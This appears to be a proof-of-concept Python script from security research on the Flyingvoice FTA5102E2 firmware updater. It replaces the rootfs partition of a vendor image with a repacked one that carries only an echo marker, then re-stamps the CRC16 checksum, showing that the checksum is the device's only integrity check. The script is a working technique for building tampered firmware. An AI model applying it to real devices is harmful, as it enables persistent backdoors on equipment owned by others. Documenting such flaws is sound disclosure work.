#!/usr/bin/env python3
"""Build attacker-modified ("backdoored") firmware images for Flyingvoice FTA5102E2.

Vendor image layout (8 192 916 bytes):
  0x000000  96-byte ABC header   0x00 magic 88 28 02 58 | 0x0c CRC16 of image A
                               | 0x28 Clayout_ver | 0x2c CRC16 of image C | 0x38 "[fwr9202]"
  0x000060  image A: uImage kernel (lzma) + SquashFS xz, up to 0x7a3060
  0x7a3060  image C: uImage "SPI Flas" standalone tool, up to EOF

Image A is replaced by a re-packed rootfs carrying one extra rcS line (a console
echo marker). The kernel part and the header stay byte-identical except for the two
CRC16 fields the vendor updater (`/sbin/mtd_op`, mtd_update_image) compares:
  header[0x0c] = CRC-16/XMODEM (poly 0x1021, init 0) over bytes [0x60, 0x7a3060)
Both outputs are written; `*_nocrc.bin` keeps the stale vendor CRC and is the
negative control that shows the CRC16 is the only content gate.

usage: mkpoc.py <orig.bin> <rootfs_bk dir> <new.squashfs> <outdir>
"""
import binascii, struct, sys
from pathlib import Path

A_OFF, A_END = 0x60, 0x7A3060          # image A slot in the vendor file

orig, new_sq, outdir = sys.argv[1], sys.argv[3], Path(sys.argv[4])
outdir.mkdir(parents=True, exist_ok=True)
vendor = open(orig, 'rb').read()
sq = open(new_sq, 'rb').read()
assert vendor[:4] == b'\x88\x28\x02\x58' and vendor[0x38:0x41] == b'[fwr9202]'   # magic + device tag
assert len(vendor) == 8192916, len(vendor)
assert len(sq) <= A_END - A_OFF, 'new squashfs (%d) does not fit' % len(sq)

crc16 = lambda b: binascii.crc_hqx(b, 0)          # CRC-16/XMODEM, what mtd_op computes (0x40d7b8-0x40d7f8)
stored = struct.unpack_from('<H', vendor, 0x0c)[0]
print('vendor image : CRC16(A) stored=0x%04x computed=0x%04x  CRC16(C) stored=0x%04x computed=0x%04x'
      % (stored, crc16(vendor[A_OFF:A_END]),
         struct.unpack_from('<H', vendor, 0x2c)[0], crc16(vendor[A_END:])))
assert stored == crc16(vendor[A_OFF:A_END])

img = bytearray(vendor)
img[A_OFF:A_END] = sq + b'\xff' * (A_END - A_OFF - len(sq))
nocrc = bytes(img)
(outdir / 'poc_fw_nocrc.bin').write_bytes(nocrc)
new = crc16(img[A_OFF:A_END])
struct.pack_into('<H', img, 0x0c, new)
(outdir / 'poc_fw.bin').write_bytes(img)
print('attacker image (CRC not re-stamped): header[0x0c]=0x%04x, computed CRC16(A)=0x%04x  -> poc_fw_nocrc.bin'
      % (stored, crc16(nocrc[A_OFF:A_END])))
print('attacker image (CRC16 re-stamped) : header[0x0c]=0x%04x, computed CRC16(A)=0x%04x  -> poc_fw.bin'
      % (new, crc16(bytes(img[A_OFF:A_END]))))
diff = [i for i in range(0, 0x60) if img[i] != vendor[i]]
print('header bytes differing from the vendor image: %s; image C untouched: %s; size: %d'
      % (['0x%02x' % i for i in diff], bytes(img[A_END:]) == vendor[A_END:], len(img)))
